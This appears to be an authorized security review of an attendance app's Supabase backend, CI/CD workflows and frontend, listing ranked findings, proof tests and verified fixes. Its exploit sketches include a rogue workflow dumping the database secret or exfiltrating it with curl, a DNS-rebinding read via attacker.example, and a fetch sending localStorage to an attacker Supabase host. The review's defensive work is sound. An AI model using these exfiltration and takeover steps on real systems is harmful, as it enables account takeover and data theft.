# Security review: phase 2 (backend, CI/CD, dev server)

Authorized review of this repo's own code. Nothing external was attacked, and no live Supabase project exists, so everything below was tested against the tester's PGlite harness (`tests/db/harness.js`) and local copies of the scripts.

- **Scope:** `supabase/schema.sql`, `supabase/first_hr.sql`, `.github/**` (Cloudflare Pages version, 15:19), `scripts/**`, `README.md` (setup steps only).
- **Not yet reviewed:** `index.html`, `js/**`, `css/**`. The frontend is still being written. XSS, CSP, CSV and auth-option checks (ATTACKS.md F-03..F-10) follow when the master says it has landed.
- **Method:** threat model (`THREAT_MODEL.md`), attack catalogue (`ATTACKS.md`), runnable attacks (`db.attack.test.js`, `ci.attack.test.js`), line-by-line reading.
- **Severity scale:** as defined in THREAT_MODEL.md §1.

## How to run

```
node --test security/
```

Both files are picked up by `npm test`, so they run in CI and before every DB deploy. Open findings are `todo` tests: they run, show ⚠ and the finding id, and do not fail the build. When a fix lands, its todo starts passing, and the `{ todo }` marker should then be removed so it guards against regressions.

## Results (2026-12-14)

| Suite | Tests | Pass | Todo (open finding) | Fail |
|---|---|---|---|---|
| `security/db.attack.test.js` | 30 | 25 | 5: F-01 ×2, F-04, F-05, F-07 | 0 |
| `security/ci.attack.test.js` | 17 | 13 | 4: F-02, F-03, F-08, F-15 | 0 |

Full `npm test`: 305 tests, 295 pass, 8 todo, 2 fail. Both failures are the tester's `first_hr.sql` bootstrap tests. `first_hr.sql` now stops on purpose while its `YOUR_GMAIL_HERE` placeholder is still in place, and the test does not substitute it. That is not a security issue: the tester should replace the placeholder before running the file. The CI-05b todo was added after this run.

## Findings, ranked

| Id | Sev | Where | One line |
|---|---|---|---|
| F-01 | High | schema.sql:186 | `link_profile` trusts the JWT `email` claim, so any Google user who can get that claim takes over an unlinked profile, including the first HR. |
| F-02 | Medium | README.md:78, :89; ci-deploy.yml deploy job | Deploy secrets are repository secrets, readable by a workflow on any branch. |
| F-03 | Medium | db-deploy.yml (psql line) | psql errors print the failing SQL and row values into a public Actions log. |
| F-04 | Medium | schema.sql:251, :259 | Supervisors can write any date ±366 days: back-dating and minting comp-off. |
| F-05 | Medium | schema.sql:134–142 | Rate limits are per RPC and check-then-insert with no lock, so the real write cap is about 150/min plus bursts. |
| F-06 | Low | README.md:95–96; db-deploy.yml | Production environment reviewer is "optional"; schema.sql auto-applies on push. Partly closed by test CI-08. |
| F-07 | Low | schema.sql:189–190 | The `link` audit row omits which Auth user linked. |
| F-08 | Low | scripts/serve.mjs:18–46 | No `Host` check (DNS rebinding reads the whole repo); it serves the whole repo root. |
| F-09 | Low | ci-deploy.yml "Stage site files" | No `_headers` file, so no real CSP, `frame-ancestors`, nosniff or HSTS headers, although Cloudflare Pages supports them. |
| F-10 | Low | schema.sql:375–377 | `set_supervisor` accepts an HR or a supervisor as a team member, and allows cycles. |
| F-11 | Low | schema.sql:24, :27 | No length limit on `department` or `email`. |
| F-12 | Low | README.md:50 | `http://localhost:5173/` stays in the production redirect allowlist. |
| F-13 | Low | ci-deploy.yml, db-deploy.yml (`npm ci`) | Install scripts run in CI. |
| F-14 | Low | README.md | Hardening settings missing: repo (G-19) and Supabase Auth/API. |
| F-15 | Low | ci-deploy.yml wrangler-action steps | No `wranglerVersion`, so the CLI that receives the Cloudflare token is downloaded unpinned. |
| I-1..I-6 | Info | various | See the Info section below. |

### F-01 (High): profile takeover through the JWT email claim

- **Where:** `supabase/schema.sql:186`, `where email = lower(auth.jwt() ->> 'email') and user_id is null and active`. The provider check on line 180 reads `app_metadata.provider`, which only proves that the user's *first* identity was Google.
- **Exploit:**
  1. HR runs `first_hr.sql`, or adds a new employee, which creates an unlinked profile for `boss@gmail.com`.
  2. Before that person first signs in, an attacker signs in with their own Google account.
  3. The attacker gets the victim's address into the `email` claim of their own session. Ways to do that:
     - an Auth email change (`auth.updateUser({ email })`, confirmed or not depending on the project's settings);
     - an admin or dashboard edit;
     - a later identity link;
     - or a Google Workspace account whose `email_verified` is false.
  4. The attacker calls `link_profile()`.
  5. The profile now belongs to the attacker. When the target is the first HR, the attacker owns the whole system: every employee's data, roles and audit log.
- **Mitigation today:** README Step 3 turns the Email provider off. That probably blocks the self-service email-change path in current Supabase Auth. But a database rule must not depend on a dashboard toggle that someone can flip later.
- **Proof:** `L-05` and `L-07` (todo; both link today), with `L-06` as the positive control.
- **Fix (backend):** take the email from the Google identity, not from the JWT:

  ```sql
  select lower(i.identity_data ->> 'email') into v_email
    from auth.identities i
   where i.user_id = auth.uid() and i.provider = 'google'
     and coalesce((i.identity_data ->> 'email_verified')::boolean, false)
   order by i.created_at limit 1;
  if v_email is null then raise exception 'not_registered'; end if;
  ```

  Then match `email = v_email`.
- **Shim note (tester):** the test shim has no `auth.identities` table. `db.attack.test.js` creates a minimal one when it is missing (`IDENTITIES`); adding it to `supabase-shim.sql` would keep the harness faithful.

### F-02 (Medium): deploy secrets readable from any branch

- **Where:**
  - README.md:78 and :89 say "New repository secret" for `CLOUDFLARE_API_TOKEN`, `CLOUDFLARE_ACCOUNT_ID` and `SUPABASE_DB_URL`.
  - The ci-deploy `deploy` job has no `environment:`.
- **Exploit:** anyone with push access pushes a branch that adds a workflow:
  - `on: push` → `run: psql "${{ secrets.SUPABASE_DB_URL }}" -c 'select * from profiles'`, or exfiltrate with `curl`.
  - The same works with a stolen personal access token, or a compromised collaborator account.
  - The `production` environment's "main only" rule doesn't help. It protects **environment** secrets, not repository secrets.
  - The DB URL is the postgres superuser string. It bypasses RLS and the audit log.
- **Proof:** `CI-02c` (todo).
- **Fix (devops, README):**
  - Add `SUPABASE_DB_URL` under Settings → Environments → `production` → Environment secrets.
  - Add the Cloudflare pair to an environment as well, either `production` or a separate `cloudflare` one, limited to `main`.
  - Add `environment: production` (or `cloudflare`) to the ci-deploy `deploy` job.
  - Delete the repository-level copies.
  - Make "Required reviewers" mandatory, not optional (see F-06).

### F-03 (Medium): schema errors can leak SQL and data into a public log

- **Where:** `.github/workflows/db-deploy.yml`, `run: psql "$SUPABASE_DB_URL" -v ON_ERROR_STOP=1 -f supabase/schema.sql`.
- **Exploit:** the repo is public, so its Actions logs are public. When a statement fails, psql prints the error with `DETAIL`, `CONTEXT` and the statement. Failing data in a `DETAIL` line includes row values: a unique violation prints the key, which can be an employee email. Any reader of the repo sees it.
- **Proof:** `CI-07b` (todo).
- **Fix (devops):** `psql "$SUPABASE_DB_URL" -q -v ON_ERROR_STOP=1 -v VERBOSITY=terse -f supabase/schema.sql`.
- **Already correct:** the secret check and the deploy itself use `env:`, never `${{ }}` inside `run:`. That is verified by `CI-02`.

### F-04 (Medium): supervisor back-dating and comp-off minting

- **Where:** `schema.sql:251` allows any date where `abs(p_date - current_date) <= 366`. Line 259 checks only team membership, not the date.
- **Exploit:** a supervisor marks a team member, or the supervisor's friend on the team, `P` on each of the last 52 Sundays. Each worked Sunday is one comp-off day under the contract rules, so this mints up to 52 paid days. They can also rewrite last year's absences to `P` before payroll, or set `HOL` on arbitrary dates. Every change is audited, so this is detectable, but nothing stops it.
- **Proof:** `S-13` (todo).
- **Fix (backend, contract G-3):** for `role = 'supervisor'`, allow `p_date between current_date - 7 and current_date` (or the window the master picks). HR keeps ±366. Raise `invalid_input`, or a new code `date_locked`; a new code needs a CONTRACT §8 update.

### F-05 (Medium): rate limits are per RPC and racy

- **Where:** `schema.sql:134–142`. The `rate_log` count is filtered by `rpc = p_rpc`, and the count and the insert are separate statements with no lock.
- **Exploit:**
  - A signed-in user cycles through 5 write RPCs, getting 5 × 30 = 150 writes a minute instead of 30. The read RPCs work the same way.
  - The pool runs parallel requests on separate connections, and each reads the same count before any of them inserts, so a burst of N parallel calls all pass.
  - The impact is flooding the audit table and the free-tier database, not a confidentiality loss.
- **Proof:** `R-06` (todo). The race can't be tested on single-connection PGlite.
- **Fix (backend, G-5):**
  - Count per user and per class (`'write'` or `'read'`), not per RPC.
  - Put `perform pg_advisory_xact_lock(hashtextextended(auth.uid()::text, 0));` before the count.
  - The existing `shortcut:` comment on refused calls not being counted is acceptable (R-07 documents it).

### F-06 (Low): DB deploy without a mandatory human gate

- **Where:**
  - README.md:96 says "Optional but recommended: tick Required reviewers".
  - db-deploy.yml applies on every push to main that touches schema.sql.
- **Exploit:** a reviewed-but-wrong PR, or a branch-protection bypass by an admin, ships a destructive DDL straight to live data.
- **Already mitigated:**
  - `CI-08` now fails `npm test` (which gates the deploy) on any top-level `drop table|schema|column`, `truncate`, `delete from`, `update … set`, or column type change outside function bodies.
  - schema.sql runs in one transaction (`begin;` / `commit;`, checked by CI-07).
  - `ON_ERROR_STOP=1` is set.
- **Fix (devops, README):** make Required reviewers a required step, not an optional one. A real migration that must drop something edits the CI-08 allowlist in the same PR, so the change is visible in review.

### F-07 (Low): link audit lacks the Auth user

- **Where:** `schema.sql:189–190`. The row stores `changed_by = r.id` and `new_value = r.email`.
- **Exploit:** after an F-01-style takeover, the audit says only "the profile linked itself". The Auth user id that did it is not recorded, so incident response can't tell which Google account to ban.
- **Proof:** `L-14` (todo).
- **Fix (backend):** `new_value = jsonb_build_object('email', r.email, 'auth_user', auth.uid())::text`.

### F-08 (Low): dev server DNS rebinding and whole-repo exposure

- **Where:** `scripts/serve.mjs`. There is no `Host` check, and `ROOT` is the repo root.
- **Exploit:** while the developer runs `node scripts/serve.mjs`:
  - a page they visit rebinds its own hostname to 127.0.0.1;
  - it then reads `http://attacker.example:5173/` same-origin, which gives it any file in the repo except dot-paths.
  - Low, because the repo is public anyway. The value would be in local, uncommitted files such as an edited `js/config.js` or `supabase/first_hr.sql` holding the real HR email.
- **Traversal is solid:** 17 encodings, including `%2e%2e`, `%5c`, `.%2e`, NUL, broken UTF-8, `C:` and `//`, all give 403, 400 or 404 (`CI-10`).
- **Proof:** `CI-10b` (todo).
- **Fix (devops):**
  - `if (!/^(localhost|127\.0\.0\.1):5173$/.test(req.headers.host ?? '')) return send(421);`
  - Optionally serve only `index.html`, `css/` and `js/`.

### F-09 (Low): no HTTP security headers, although the host now supports them

- **Where:** ci-deploy.yml "Stage site files" copies `index.html css js` only.
- **Exploit:** a meta CSP cannot set `frame-ancestors`, so a framed, already signed-in copy of the app can be click-jacked into "Make HR" or "Deactivate" (T-25). There is also no nosniff or HSTS header.
- **Fix:**
  - Frontend: add `_headers` with:
    - `/*`
    - `Content-Security-Policy: <the meta CSP> ; frame-ancestors 'none'`
    - `X-Content-Type-Options: nosniff`
    - `Referrer-Policy: no-referrer`
    - `Strict-Transport-Security: max-age=31536000`
  - DevOps: add `_headers` to the `cp` line.
  - The checks will be added in the frontend phase (F-07 in ATTACKS.md).

### F-10 (Low): set_supervisor accepts odd teams

- **Where:** `schema.sql:375–377`. It checks only that the supervisor is an active supervisor and is not the employee.
- **Exploit:**
  - HR can put an HR profile, or another supervisor, on a supervisor's team. That supervisor then sees that person's attendance and can write it. A supervisor can't edit themselves (line 259), but A↔B cycles are allowed, so two supervisors can mark each other.
  - This needs HR to act, so it is a mistake path, not an attack path.
- **Fix (backend):** reject when the employee's role is `hr`. Optionally reject when the employee is a supervisor whose own chain reaches `p_supervisor`; a one-level check is enough at this size.

### F-11 Low: two unbounded text columns

- **Where:** `schema.sql:27` `department text` and `schema.sql:24` `email` (format check only). Every other text column is bounded (`full_name` 100, `emp_code` 20, `label` 50, `note` 500).
- **Exploit:** HR (or a hijacked HR session) stores megabyte departments/emails that bloat every `profiles` read, export and the audit row (the audit stores the full JSON).
- **Fix (backend):** `check (char_length(department) <= 100)`, `char_length(email) <= 254`.

### F-12 (Low): localhost stays in the production redirect allowlist

- **Where:** README.md:50.
- **Exploit:** any local process on port 5173 receives sign-in redirects, for example another project's Vite dev server, or malware. With PKCE the code is useless without the verifier, which lives in the real origin's storage, so this is Low.
- **Fix (README):** after go-live, remove `http://localhost:5173/`, or use a separate free dev project for local work.

### F-13 (Low): `npm ci` runs install scripts

- **Where:** the `test` jobs in ci-deploy.yml and db-deploy.yml. The deploy job of db-deploy, which holds the secret, does not run npm. Good.
- **Exploit:** a compromised future version of a dependency runs code in CI. The only dependency today is `@electric-sql/pglite`, which has no install scripts, and those jobs hold no secrets.
- **Fix (devops):** `npm ci --ignore-scripts`. Dependabot is already on for npm.

### F-14 (Low): hardening settings missing from the README

Missing repo settings (G-19):
- secret scanning and push protection on;
- default workflow token read-only;
- "Allow GitHub Actions to create and approve pull requests" off;
- fork PR workflows need approval for all outside contributors.

Missing Supabase settings:
- **Anonymous sign-ins off.** An anonymous user is `authenticated` and could call every RPC. `link_profile` rejects them, and every other RPC answers `not_registered`, so this is only defence in depth.
- **Manual identity linking off** (relates to F-01).
- **Exposed schemas** stays `public` only, never `private`.
- **Secure email change on.**

### F-15 (Low): the wrangler CLI version is not pinned

- **Where:** ci-deploy.yml, both `cloudflare/wrangler-action` steps, which set no `wranglerVersion`.
- **Exploit:**
  - The action is pinned to a commit SHA, but when the repo has no `wrangler` dependency, the action installs the wrangler CLI from npm at run time.
  - The version installed is the action's built-in default, and its transitive dependencies are resolved fresh with no lockfile. Check the action's README for the exact behaviour of v4.1.3.
  - That code runs with `CLOUDFLARE_API_TOKEN` in its environment, so a compromised wrangler release or dependency gets the token.
- **Proof:** `CI-05b` (todo).
- **Fix (devops):** set `wranglerVersion: '<exact x.y.z>'` on both steps. Dependabot cannot bump that input, so review it during upgrades.

## Cloudflare Pages deploy (master's questions, 2026-12-14)

**1. Token scope.**
- README Step 6 asks for a custom token with exactly one row: Account → Cloudflare Pages → Edit, limited to the user's own account. No zone, DNS, Workers or member rights. That is the least privilege the deploy needs, and correct.
- "Pages: Edit" is account-wide: it covers every Pages project in that account, not only `ippe-attendance`.
- Add to the README:
  - Set a TTL end date on the token and rotate it yearly.
  - Keep this Cloudflare account for this app only, or accept that other Pages projects in it share the risk.
  - Turn on 2FA for the Cloudflare and GitHub accounts.
- Client-IP filtering is not practical, because GitHub-hosted runner IPs change.

**2. Pinning.**
- Both wrangler-action steps use `cloudflare/wrangler-action@953926a2e2182532811c01a25e53647d93bf07c0 # v4.1.3`, a full SHA. `CI-05` verifies every `uses:` on each run.
- Gap: the wrangler CLI that the action downloads is not pinned (F-15).
- Dependabot (`github-actions`, weekly) will propose SHA bumps; review those PRs, don't auto-merge them.

**3. No exposure to pull requests.**
- The `deploy` job runs only when `github.ref == 'refs/heads/main'` and the event is `push` or `workflow_dispatch`. On a `pull_request` event the ref is `refs/pull/N/merge`, so the job, and with it every secret, is skipped. Fork PRs get no secrets from GitHub in any case.
- There is no `pull_request_target` or `workflow_run`.
- The token reaches only:
  - a shell check through `env:`;
  - the action's `apiToken` input, which GitHub masks in the log;
  - never `${{ }}` inside `run:`.
- The PR `test` job holds no secrets.
- Verified by `CI-02` and `CI-04`.
- The remaining path is **not** PRs: anyone with push access, or a stolen PAT, can push a branch with a new workflow that reads repository secrets. See **F-02**. Make them environment secrets limited to `main`.

**4. What a leaked token could do.** It is as good as an HR session for whoever holds it.
- **Replace the live site.** `wrangler pages deploy` of attacker content to `ippe-attendance` on branch `main` serves attacker HTML and JS from the real origin. That script:
  - reads the Supabase session from `localStorage` of every user who opens the page, HR included;
  - calls every RPC as them: reads all attendance, changes roles, deactivates people, marks attendance;
  - can show a fake Google sign-in.
  - Supabase's redirect allowlist doesn't help, because the origin is the legitimate one.
- **Run server code on the origin.** A Pages deploy may include a `_worker.js` or `functions/` folder, which runs server-side on the same hostname. With it the attacker can proxy or log requests, or set cookies.
- **Phish.** Preview deploys on `<branch>.ippe-attendance.pages.dev` are a different origin, so they get no tokens, but they look trustworthy.
- **Damage availability and settings.** The attacker can:
  - delete deployments or the project;
  - change project settings and environment variables;
  - attach a custom domain they control.
  - The same applies to every other Pages project in the account.
- **What it cannot do:**
  - read the database directly;
  - touch DNS zones, Workers outside Pages, or account members;
  - recover `SUPABASE_DB_URL`.
- **If it leaks:**
  1. Revoke the token in Cloudflare (My Profile → API Tokens).
  2. Roll back to the last good deployment in the Pages dashboard.
  3. Check the Cloudflare audit log.
  4. Ask everyone to sign out, and revoke Supabase sessions: Auth → Users, or rotate the JWT secret.
  5. Read `attendance_audit` for changes in the exposure window.
- **Reducing the blast radius:**
  - environment secrets (F-02);
  - the token TTL;
  - security headers through `_headers` (F-09), which don't stop a malicious deploy but stop third-party framing.
  - Supabase sessions in `localStorage` are the frontend's choice. Short JWT expiry in Supabase Auth settings (for example 1 hour) limits how long stolen sessions stay useful.

## Info (no action required, or for awareness)

- **I-1. Lenient casts:**
  - `save_day` stores `note: ["x"]` as the text `'["x"]'`.
  - `upsert_employee` accepts `wfh_eligible: 'yes'` as `true`, a Postgres boolean literal.
  - Neither causes a raw error or crosses a boundary (S-07).
- **I-2.** `save_day` raises `invalid_input` for inactive employees (`schema.sql:262`), so HR cannot correct a leaver's last days after deactivating them. Reactivate, fix, then deactivate again.
- **I-3.** `current_date` is the database's date, in UTC on Supabase. Around midnight IST the ±366 window and "today" are off by one day. This matters for F-04's window.
- **I-4.** `keepalive.yml` imports `js/config.js` with Node, so frontend code runs in CI. That is acceptable because it runs on main only, with no secrets. Keep `config.js` free of side effects.
- **I-5.** `first_hr.sql`'s `on conflict … do update set role = 'hr', active = true` is a recovery path. Anyone with SQL editor access already owns the database, so no new risk.
- **I-6. Same-day duplicate rows:** `save_day` with the same employee twice keeps the last row (S-08). That is documented behaviour, not a bug.

## Verified secure (positive results)

- **Grants and catalog:**
  - anon can call only `ping()`;
  - no function is executable by PUBLIC;
  - authenticated has no table write and no sequence privilege;
  - every SECURITY DEFINER function pins `search_path = ''`;
  - the RLS policies hide other people's profiles.
  - (C-01..C-04, P-01, P-02, P-04, plus the tester's security suite.)
- **search_path hijack:** a fake `evil.profiles` or `evil.lower()` changes nothing (D-01, D-02).
- **Identity:**
  - a missing or empty email, or a non-Google provider, cannot link;
  - an inactive profile cannot link;
  - linking twice does not move the link (L-03, L-04, L-12).
- **IDOR:**
  - employees see only themselves and supervisors only their team (I-03, I-05, I-06);
  - strangers get `not_registered` on every RPC and inactive users get `inactive` (I-08);
  - the role and argument matrix rejects every cross-role write (I-09, I-10);
  - nulls give `invalid_input` (I-11).
- **save_day:**
  - mass-assignment keys (`marked_by`, `att_date`, `id`) are ignored (S-06);
  - odd JSON shapes give contract codes (S-07);
  - XSS and formula strings are stored verbatim, which is safe at the database layer; output encoding is the frontend's job (S-12).
- **Rate limits:** changing the arguments does not reset the limit (R-04); refused calls are never counted (R-07, accepted).
- **last-HR lock:** `guard_last_hr` takes `for update` on the HR rows (`schema.sql:149`). Resolved since phase 1 (G-4).
- **Atomic deploy:** `begin;` and `commit;` wrap schema.sql. Resolved since phase 1 (G-15).
- **CI/CD:**
  - all actions are SHA-pinned;
  - top-level `contents: read`; the only write scope is CodeQL's `security-events`;
  - `persist-credentials: false` on every checkout;
  - no `pull_request_target` or `workflow_run`;
  - secrets are only in main-only deploy jobs, only through `env:` or action inputs, never interpolated into `run:`;
  - no artifact uploads or dumps;
  - the deploy stages only `index.html`, `css/` and `js/`;
  - no secret anywhere in the tree; `.gitignore` covers `.env*`.
  - (CI-01..CI-09.)
- **Dev server:** path traversal is closed (CI-10).

## Fix routing (for the master)

| Owner | Items |
|---|---|
| Backend | F-01 (High), F-04, F-05, F-07, F-10, F-11 |
| DevOps | F-02, F-03, F-06, F-08, F-13, F-15; the `_headers` copy step for F-09; README items in F-12 and F-14 |
| Frontend | the `_headers` file for F-09; pending phase-2b review of `index.html` and `js/**` |
| Tester | fix `tests/db/bootstrap.test.js` for the new `YOUR_GMAIL_HERE` placeholder (2 failing tests); add `auth.identities` to `tests/db/supabase-shim.sql` (needed for the F-01 fix and its tests) |
| Master | CONTRACT §8: a new error code if F-04 uses `date_locked`; §9 if F-05 changes the limit semantics |

---

# Phase 2b: frontend review (`index.html`, `css/style.css`, `js/**`, `_headers`)

- **Reviewed:** the 11 modules, index.html, style.css and the new `_headers`, read line by line on 2026-12-14 after the frontend landed.
- **Runnable checks:** `security/frontend.attack.test.js`, 17 tests. Static scans of `js/**` and `index.html`, `toCsv` run against formula payloads, CSP parsing, auth options, role gating and RPC shape.
- **Result:** 12 pass, 5 todo (open findings), 0 fail.
- **What needs a live project:** rendering checks (ATTACKS F-05, F-06 live) need a real Supabase project. They stay manual, in the style of `tests/E2E_CHECKLIST.md`.

**Verdict:** no XSS sink, no CSV formula hole, and no auth flaw found. The findings below are defence-in-depth hardening and one functional bug.

| Id | Sev | Where | One line | Owner |
|---|---|---|---|---|
| P2B-05 | **Functional bug, high priority** (not security) | js/people.js:57, js/codes.js:40, :57 | `upsert_employee` and `upsert_status_code` are called with bare keys, but both take one `p jsonb` (CONTRACT §6). PostgREST finds no matching function, so saving a person or a code always fails with the generic error. | Frontend |
| P2B-01 | Low | js/app.js:53–59 | `?error_description=` text from the URL is shown in the alert box (content spoofing). | Frontend |
| P2B-02 | Low | index.html:6, _headers, js/api.js:2 | `script-src` allows the whole of jsDelivr, and the supabase-js module cannot carry an SRI hash. | Frontend |
| P2B-04 | Low | index.html:6, _headers | `connect-src https://*.supabase.co` allows every Supabase project as an exfiltration target. | Frontend, README |
| P2B-03 | Low | js/api.js:7, js/app.js:50 | Sessions persist in `localStorage`, and sign-out is local, so on a shared PC the next person is still signed in until someone clicks Sign out. | Frontend, README |
| P2B-06 | Info | index.html:6, _headers | Trusted Types could be enforced for free, since the code has no sinks. | Frontend |
| P2B-07 | Info | js/audit.js:7–8, :87 | An audit export makes up to 50 `get_audit` calls. Once F-05 makes the 60 reads/min a shared per-user budget, a large export can hit `rate_limited`. | Frontend |

### P2B-05: RPC argument shape (functional)

- **Problem:**
  - `rpc('upsert_employee', { email, full_name, … })` makes PostgREST look for `upsert_employee(email, full_name, …)`. It doesn't exist, so the call fails with PGRST202. `unwrap` turns that into an unknown code, and the HR user sees "Something went wrong".
  - Same for both `upsert_status_code` calls.
  - Nothing is written, so there is no data risk, but HR cannot add people.
- **Fix:**
  - `rpc('upsert_employee', { p: { ...(editId && { id: editId }), email, … } })`.
  - Same for `upsert_status_code` (`{ p: { code, … } }`).
- **Check:** `RG-03` (todo) turns green when fixed. The tester's E2E checklist should cover "add a person" end to end.

### P2B-01: error text from the URL

- **Exploit:** someone sends staff a link to the real site, e.g. `https://ippe-attendance.pages.dev/?error_description=Your%20account%20is%20suspended.%20Call%20HR%20on%20%2B91…`.
- **What the page shows:** "Error: Sign-in failed: Your account is suspended. Call HR on +91…", in the real app's alert box on the real domain. It is rendered with `textContent`, so this is not XSS, only phishing text with the app's credibility.
- **Fix:** ignore the value and show a fixed "Sign-in failed or was cancelled. Try again." Optionally `console.info` the raw text for debugging.
- **Check:** `F-06` (todo).

### P2B-02: whole-CDN script allowlist

- **Problem:**
  - `script-src 'self' https://cdn.jsdelivr.net` lets any file on jsDelivr run, which means any npm package or GitHub repo. If an HTML injection ever appears, it becomes script execution, because jsDelivr hosts known CSP-bypass gadgets.
  - A compromise of jsDelivr itself would also run code next to every session token. SRI is not available for static ES module imports.
  - No injection exists today (F-04 passes), so this is defence in depth.
- **Fix, preferred:**
  - Vendor `@supabase/supabase-js@2.120.0` as one ESM file in `js/vendor/`, and import it relatively.
  - Drop jsDelivr from `script-src` in both `index.html` and `_headers`.
  - Dependabot can't bump a vendored file, so record the version in a comment.
- **Fix, minimum:** narrow to `https://cdn.jsdelivr.net/npm/@supabase/`. Check the Network tab first: the `+esm` bundle may import other packages' paths from jsDelivr, and those would need listing too.
- **Check:** `F-07b` (todo).

### P2B-04: wildcard connect-src

- **Problem:** after any injection, `fetch('https://attacker-project.supabase.co/…', { body: localStorage… })` is allowed.
- **Fix:**
  - At setup, replace `https://*.supabase.co` with the exact project URL in both the meta CSP and `_headers`.
  - Add `wss://<project>.supabase.co` only if Realtime is ever used; it is not today.
  - README Step 5 should say so next to `js/config.js`.
- **Check:** `F-07c` (todo). `F-07f` already fails CI if the two CSPs drift apart.

### P2B-03: shared devices

- **Problem:**
  - supabase-js keeps the refresh token in `localStorage`, so closing the tab does not sign out.
  - "Sign out" uses `scope: 'local'`, which ends this browser's session only. That is correct.
  - On a shared office PC, the next user opens the page signed in as the previous person, who could be HR.
- **Fix, pick one:**
  - Pass `auth: { storage: sessionStorage }` to `createClient`. The session then ends when the tab closes, at the cost of signing in once per tab.
  - Or keep `localStorage` and add a README line: "On shared computers, always click Sign out."
  - Either way, set a short JWT expiry (Supabase Auth → Sessions, e.g. 3600 s). Inactivity timeouts are a paid feature.

### P2B-06: Trusted Types (optional)

- **Suggestion:** add `require-trusted-types-for 'script'; trusted-types 'none'` to both CSPs. Chromium then throws on any `innerHTML`-style sink, turning F-04's static check into a runtime guarantee.
- **Check first:** load every screen with DevTools open. supabase-js must not trip it.
- **Other optional headers in `_headers`:**
  - `Cross-Origin-Opener-Policy: same-origin`. This is safe because sign-in uses a full redirect, not a popup.
  - `Permissions-Policy: camera=(), microphone=(), geolocation=()`.

### Verified secure (frontend)

- **No HTML or JS-string sinks:**
  - none of `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `Function`, string timers, `srcdoc`, `javascript:`, `setAttribute('style'|'href'|'src'|'on*')`, `user_metadata` (F-04);
  - `el()` appends data as text nodes and sets properties, never markup (F-04c);
  - no inline script, handler or style in index.html (F-04b).
- **CSV:**
  - `toCsv` neutralises `= + - @ \t \r` triggers, header cells included, and keeps quotes, commas and CRLF inside one cell, over 19 payloads (F-03);
  - all four downloads go through `toCsv` and the single BOM-adding `download()` (F-03b).
- **CSP:**
  - `default-src 'none'`, no `unsafe-inline` or `unsafe-eval`, `base-uri`, `object-src` and `form-action` all `'none'`, the meta tag before any script (F-07);
  - `_headers` adds `frame-ancestors 'none'`, nosniff, `no-referrer` and HSTS, and matches the meta CSP (F-07d, F-07f).
  - This closes phase-2 F-09 for the frontend part. DevOps copies `_headers` into `_site`.
- **Auth:**
  - PKCE;
  - `redirectTo` is built from `location.origin + location.pathname` and never from a parameter;
  - logout calls `supabase.auth.signOut`;
  - `SIGNED_OUT` from any tab reloads the page and wipes rendered data;
  - `not_registered` and `inactive` sign the user out locally (F-08).
  - supabase-js is pinned to an exact version, and nothing else imports remote code (F-07e).
- **Errors:** every code the server raises, `date_locked` included, has fixed text. Unknown errors show one generic line through `textContent`; raw details go only to the console (F-09).
- **Role gating:**
  - sections follow CONTRACT roles, only allowed sections run `init()`, and a typed `#hash` cannot open a forbidden section (RG-02);
  - the page reads only `profiles` and `status_codes`, writes only through public RPCs, and never writes a table directly (RG-01);
  - the UI gating is cosmetic, and the server enforces every rule (db.attack I-03..I-11, S-06, plus the tester's security suite).

### Phase-2 todos that now pass (2026-12-14, CI and frontend files only)

These todo checks now pass:
- `CI-02c` (F-02, environment-scoped secrets);
- `CI-05b` (F-15, `wranglerVersion`);
- `CI-07b` (F-03, `VERBOSITY=terse`);
- `CI-10b` (F-08, Host check);
- `F-07d` (F-09, `_headers`).

On the master's go-ahead, after the backend fixes land, I will remove those `{ todo }` markers and re-run everything, the DB suite included.

One part of F-02 is not checked by `CI-02c` and needs a manual check: the README must also tell the owner to delete the old repository-level secrets.

## Status update (2026-12-14, after the devops and frontend fixes)

**Todo markers removed.** These checks now guard against regressions:

| Check | Finding |
|---|---|
| `CI-02c` | F-02 |
| `CI-05b` | F-15 |
| `CI-07b` | F-03 |
| `CI-10b` | F-08 |
| `F-07d` | F-09 |
| `F-06` | P2B-01 |

**P2B-03 fixed:** sessions are now in `sessionStorage`. `F-08` asserts it.

**P2B-05 fixed, and `RG-03` now covers every call.**
- `RG-03` now compares **every** `rpc()` call in `js/*.js` with the parameter names in `supabase/schema.sql`.
- It fails the build on:
  - an unknown RPC;
  - a missing required parameter;
  - an extra or misspelled key;
  - an argument that isn't an object literal, because then the names can't be checked.
- Spreads are resolved inside the file: `...f` from a local `() => ({...})` and `...(cond && {...})`.
- A mutation run against a fake file confirmed all four failure cases are caught.

**Results:** `node --test security/frontend.attack.test.js security/ci.attack.test.js` gives 34 tests: 32 pass, 2 todo, 0 fail.

**Still open:**
- **P2B-02:** the frontend is narrowing `script-src`. `F-07b` passes once both CSPs use the `@supabase/` path.
- **P2B-04:** `connect-src` gets the exact project host at setup. `F-07c` covers it.
- **Backend F-01, F-04, F-05, F-07, F-10 and F-11** are in progress. The DB suite is re-run at the final pass.

## Final pass (2026-12-14): backend fixes verified

**Full `npm test`, database suite included: 364 tests, 363 pass, 0 fail, 1 todo.**
- The one todo is `F-07c` (P2B-04). It waits for the real project host at setup.
- The security suites hold 65 of those tests: 30 DB, 17 CI, 18 frontend. 64 pass, and 1 is the todo.

| Finding | Fix (read in `supabase/schema.sql`) | Check, now a hard test |
|---|---|---|
| F-01 High | `link_profile` takes the email from the user's oldest `auth.identities` row with provider `google` and `email_verified = 'true'`, never from the JWT. | L-05 (JWT carries the victim's email, the verified identity doesn't), L-07 (unverified), L-06 positive control |
| F-04 | Supervisors may write only `private.today() - 7` through `private.today()`, today being Asia/Kolkata, else `date_locked`. HR keeps ±366 days. | S-13 |
| F-05 | `check_rate` counts per user and per class (`read` / `write`), behind `pg_advisory_xact_lock` on the user. | R-06 (the race is still untestable on PGlite) |
| F-07 | The link audit stores `{"email", "auth_user"}`. | L-14 |
| F-10 | `set_supervisor` rejects HR team members and A↔B cycles. | tester's suite |
| F-11 | `email` ≤ 254 and `department` ≤ 100, as constraints guarded with `pg_constraint` so a re-run is safe. | tester's suite |
| P2B-02 | `script-src` is exactly `'self'`, `https://cdn.jsdelivr.net/npm/@supabase/` and the two exact files `tslib@2.8.1/+esm` and `iceberg-js@0.8.1/+esm`, in the meta CSP and in `_headers`. | F-07b (exact set), F-07b2 (self-check: the bare host, the `/npm/` root, unpinned or partial versions, `/gh/` and other packages are all rejected), F-07f (the two CSPs match) |

**Test changes this pass:**
